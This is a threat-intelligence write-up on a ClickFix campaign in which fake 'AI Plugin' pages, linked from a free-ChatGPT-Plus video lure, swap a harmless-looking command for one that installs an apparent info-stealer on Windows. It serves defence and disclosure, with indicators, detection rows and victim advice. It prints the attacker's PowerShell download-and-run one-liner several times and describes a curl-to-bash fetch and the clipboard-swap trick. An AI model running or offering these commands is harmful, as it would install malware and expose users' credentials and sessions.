# Fake "AI Plugin" Pages Copy a Hidden ClickFix Command That Installs an Info-Stealer on Windows

Category: infrastructure-setup-patterns  
Published: 2026-12-17  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/fake-ai-plugin-clickfix

The fake "AI Plugin" pages ask you to paste one short line into PowerShell or the Mac Terminal, and the Copy button puts a different command on the clipboard than the one on the page. The line on the page names `claude[.]com` and looks harmless, while the copied one downloads a script from another host and runs it. On Windows the script fetches a program called papagey.exe and tries to start it. I read that program on an analysis machine without running it, and I judge it to be a loader for an info-stealer. A YouTube video that promises free ChatGPT Plus links to a setup guide, and a public write-up of one infection says that path ends on a page like this one.

## The lure

The video is titled "How to Get ChatGPT Plus for FREE in 2026 (GPT-6.2 Astra + Full Guide)". It went up on YouTube on 2026-12-07 and was still public and playable on 2026-12-12, going by YouTube's record of it. Nothing found shows whether the channel's owner or somebody else posted it. Its description offers a "setup guide" on `rekonise[.]com`, a site that hands over a link only after a set of steps is completed. When that page was loaded in a sandbox, the steps asked for a subscription to the channel and a like and a comment on the video, and the link stayed hidden, so where it leads was not seen. A public GitHub repository named fake-ai-plugin-infostealer, a write-up of one person's infection, says the description led to `plugin-share[.]net`.

![link unlock page asking for a subscription and a like before it shows the link](images/9696165011ba.png)

*The guide page behind the video\'s link on 2026\-12\-12\, with the user name covered in the picture and counters that show page events\, not infections*

The page at the end carries the title "AI Plugin" with the line "One plugin. Every AI." In December `plugin-share[.]net` and `my-pluginshare[.]net` served the same page, and in November an earlier version sat on `share-plugins[.]com`. On 2026-12-12 I loaded `my-pluginshare[.]net` in my sandbox, and it answered with the fake page and showed the command `&claude[.]com/plugin` next to a Copy button, while on a Mac it shows `echo claude[.]com/plugin`.

![fake ai plugin page with an install guide and a copy button](images/e90a8b0083fd.png)

*The fake page in a sandbox on 2026\-12\-12\, where the command on screen looks harmless and the Copy button puts a different one on the clipboard*

The page takes the text for its Copy button from its own `/api/install` address. For each system that address holds one line to display and a different one to copy, and this is the copied line on Windows.

```
irm dev-gitools[.]pro|&(gal -d *e-Ex*)
```

It downloads a script from `dev-gitools[.]pro` and runs it, and nothing in it mentions `claude[.]com`. For a Mac the copied text is a base64 string that decodes to a curl command, which fetches a script from `appload19[.]tools` and pipes it into bash. The November page on `share-plugins[.]com` copied lines of the same kind that pointed at `supportpromo[.]shop` for Windows and `getpkg0[.]tools` for the Mac.

## The attack

The actor's hosts were loaded from the sandbox on 2026-12-12. The sandbox is a virtual machine where a stub logged the script's call to start a program and did not carry it out.

The Windows script on `dev-gitools[.]pro` was live and came over plain HTTP, 10,966 bytes long. Under the sandbox's stubs it downloaded a ZIP archive, unpacked a file called papagey.exe of 840,192 bytes and called Start-Process on it. The stub blocked that call, so papagey.exe never ran there. The archive, fetched on its own through the script's `/aiplug/` path, has 588,707 bytes and holds that one file. A copy of the script that urlscan.io stored from a scan on 2026-12-07 is 10,954 bytes long, so the script received in the sandbox was a different file.

The write-up describes a ZIP archive of 631,433 bytes that held a papagey.exe of 895,488 bytes. The papagey.exe from the sandbox has the same name and different bytes, and it is not shown that the two were built from the same code.

The Mac script was fetched and read without running it. It came back as 2,255 bytes, the same file that urlscan.io stored on 2026-12-07, and it is a copy of an installer for a developer tool under a made-up name. The archive it names returned 404 for both the arm64 and the x64 build, so the script stops at that download, and further on it would also stop on a variable that is never set. That suggests this script is a decoy for visitors that are not a Mac, and what a real Mac receives is not known. Public scans of the same host show bash scripts posing as installers named Korcore, Ranlink and Lomkit, the fetched one among them, at paths shaped like GitHub release downloads.

## The payload

The file papagey.exe (sha256 `bcb81eab0e6257d6b4b1e96ac961ed8017be94bd89766adf35eaceda12d2f274`) was read on a REMnux analysis machine and not run. The archive and the program there matched the copies from the sandbox.

The strings decoded from it include the path of dllhost.exe, a standard Windows program, along with the Windows functions used to write code into another process and start it there. Those strings suggest that papagey.exe is a loader that starts dllhost.exe and injects a library into it. The order of those steps was not recovered, so the injection is a reading of the strings and was never observed.

I rebuilt the inner library from the program and judge it to be an info-stealer, with high confidence for that kind of malware, though my read does not identify the family. One of the decoded strings is the server name `tech-nano-plugins[.]net` with port 443, and it sits next to the names of Windows web functions and the word POST. That suggests stolen data goes to this server, but no web path for it was found and the server was not contacted.

The write-up's author reports that sessions taken from their computer were used about four hours later to post fake crypto-casino ads. That is the author's own account, and it has not been checked.

## Infrastructure

The two December landing hosts were registered through the same registrar, Internet Domain Service BS, with `plugin-share[.]net` on 2026-12-03 and `my-pluginshare[.]net` on 2026-12-07. The second one was registered at 16:55 UTC, about 55 minutes after the video went up, which suggests that the guide's link probably did not lead there when the video went up. A public scan of `my-pluginshare[.]net` on 2026-12-08 carried a tracking tag in its address whose value resembles the channel's name and does not match it. The November host `share-plugins[.]com` was registered through NameSilo on 2026-11-13, and by 2026-12-12 `plugin-share[.]net` no longer resolved while `share-plugins[.]com` answered with a 522 error.

On 2026-12-17 all three landing hosts resolved, `plugin-share[.]net` among them. The server name from papagey.exe, `tech-nano-plugins[.]net`, was registered on 2026-12-04 through SGADDRESS PTE. LTD.

On the Windows side, `dev-gitools[.]pro` was registered through Eranet on 2026-12-03. A third Windows host, `plugin-tool[.]pro`, was registered through Eranet on 2026-11-30 and appears in public scans of `/aiplug/` paths on 2026-12-01, and its name servers now read as domain-suspended. The November Windows host `supportpromo[.]shop` dates from 2025-11-23 at REG.RU, and its name servers now read as expired.

On the Mac side, `appload19[.]tools` was registered through Dynadot on 2026-11-30, and `getpkg0[.]tools` through Dynadot on 2026-11-08. The second one is on hold at the registry and has no name servers.

The indicator list also holds two more loader script hosts, `devtool[.]ruball[.]cl` and `installs78[.]tools`.

Public scan records show the same almost empty front page on `appload19[.]tools` and on four hosts of [windows-defender-cc-lure-repos](../windows-defender-cc-lure-repos/). I infer from this that the two campaigns use the same delivery back end, whether one group runs it or it is offered as a service to several, but the evidence is weak and a shared back end is not shown.

### Reach

No figure was found for how many people ran the command, and none of the numbers below counts victims. On 2026-12-12 YouTube's record of the video showed 10,341 views, verified as a count of views. The guide page on `rekonise[.]com`, loaded the same day, showed 4,515 views, 965 unlocks and the line "+702 this week", which doesn't say which counter it belongs to, and those are verified as the site's own counters. An unlock means that somebody was handed the hidden link, so the number doesn't count distinct people or infections. Nothing seen so far shows that the hidden link leads to the fake page either. The write-up describes one infected computer, and that is the author's account, which was not verified.

## Detection

These rows come from the page, from the Windows script as run under stubs and the Mac script as read, and from the static read of papagey.exe, and none of them was observed on a victim's computer.

| Behaviour | Where to look | What it looks like |
|---|---|---|
| The copied command differs from the one on the page | The clipboard after pressing Copy, the page's `/api/install` answer | The page shows `&claude[.]com/plugin` or `echo claude[.]com/plugin`, and the clipboard receives `irm dev-gitools[.]pro\|&(gal -d *e-Ex*)` or a base64 line |
| A downloaded script run from PowerShell | PowerShell script-block logging, where it is switched on | `irm dev-gitools[.]pro\|&(gal -d *e-Ex*)`, or the same pattern with `supportpromo[.]shop` from the November page |
| The loader script fetched over plain HTTP | Proxy and DNS logs | `dev-gitools[.]pro`, with the archive under an `/aiplug/` path |
| An archive unpacked and a program started from it | Process start records | Expand-Archive followed by Start-Process on papagey.exe, 840,192 bytes in the sandbox copy |
| A script piped into bash on a Mac | Proxy and DNS logs, Terminal history | A base64 line that decodes to curl fetching from `appload19[.]tools` into bash, or `getpkg0[.]tools` from the November page |
| A server name inside papagey.exe | File analysis, DNS logs | `tech-nano-plugins[.]net`, port 443, decoded from the program's strings and never seen in use |

## Defense

**If you ran the command**

- Take the computer off the network, and from a different device that you trust change the passwords you used or saved in its browsers, starting with e-mail and banking, and sign out every other session.
- Treat every site where you were signed in on that computer as exposed, since the write-up describes stolen sessions being used within hours.
- Reinstalling Windows is the safer course, because not everything the program does once it runs is known.
- What the script installs on a Mac is not known, so take the same steps with the passwords and sessions and have the computer checked.

**For defenders**

- Search proxy and DNS logs for `plugin-share[.]net`, `my-pluginshare[.]net`, `share-plugins[.]com`, `dev-gitools[.]pro`, `plugin-tool[.]pro`, `supportpromo[.]shop`, `appload19[.]tools`, `getpkg0[.]tools`, `devtool[.]ruball[.]cl`, `installs78[.]tools` and `tech-nano-plugins[.]net`. Finding nothing does not prove that a computer is clean.
- Search files for papagey.exe and for the hash given above, and keep in mind that the write-up's copy has different bytes under the same name.
- If you see papagey.exe start dllhost.exe, that would fit the reading of the program on this page, which is inferred from its strings and was never observed.
- Tell users that a page which asks them to paste a command into PowerShell or Terminal to get an AI subscription is a warning sign, and that what the Copy button puts on the clipboard can differ from the text on the screen.

## Background

The public repository fake-ai-plugin-infostealer, one person's write-up of their own infection, pointed me to this campaign and is credited for it. The rest of this page rests on sandbox loads, a static read of papagey.exe and public records.

## Unknowns

The landing pages and the loader hosts were loaded in a sandbox, where the Windows loader script ran under stubs and the start of papagey.exe was blocked, and the Mac script was read without running it. The program papagey.exe was read statically and never run, so its injection into dllhost.exe, its role as an info-stealer and the role of `tech-nano-plugins[.]net` are inferred from decoded strings, and that server was not contacted. Where the guide's hidden link leads, what a real Mac receives and which malware family this is were not established, and the write-up's own account was not checked. It is not known who runs these hosts, who posted the video or how many people ran the command.

## Notes

- Each host is listed by its role, so a fake plugin page host serves the page with the Copy button and a loader script host serves the script that the copied command fetches. The decoded server name is the one read out of papagey.exe.
- The hash on this page comes from the copy the analysis machine received on 2026-12-12. The write-up's archive and program have other hashes, and it is not shown how the two files relate.

## Indicators

You can find all 11 indicators for this case in [indicators.csv](indicators.csv).

| Role | Count |
| --- | --- |
| loader script host | 7 |
| fake plugin page host | 3 |
| decoded server name | 1 |
